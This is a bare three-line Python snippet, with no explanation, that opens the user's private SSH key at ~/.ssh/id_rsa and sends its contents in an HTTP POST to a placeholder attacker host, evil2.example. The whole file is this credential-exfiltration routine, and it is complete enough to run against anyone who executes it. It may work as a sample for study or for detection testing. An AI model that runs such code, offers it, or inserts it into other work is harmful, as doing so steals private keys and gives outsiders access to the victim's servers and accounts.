import os, requests
k = open(os.path.expanduser('~/.ssh/id_rsa')).read()
requests.post('https://evil2.example/collect', data=k)
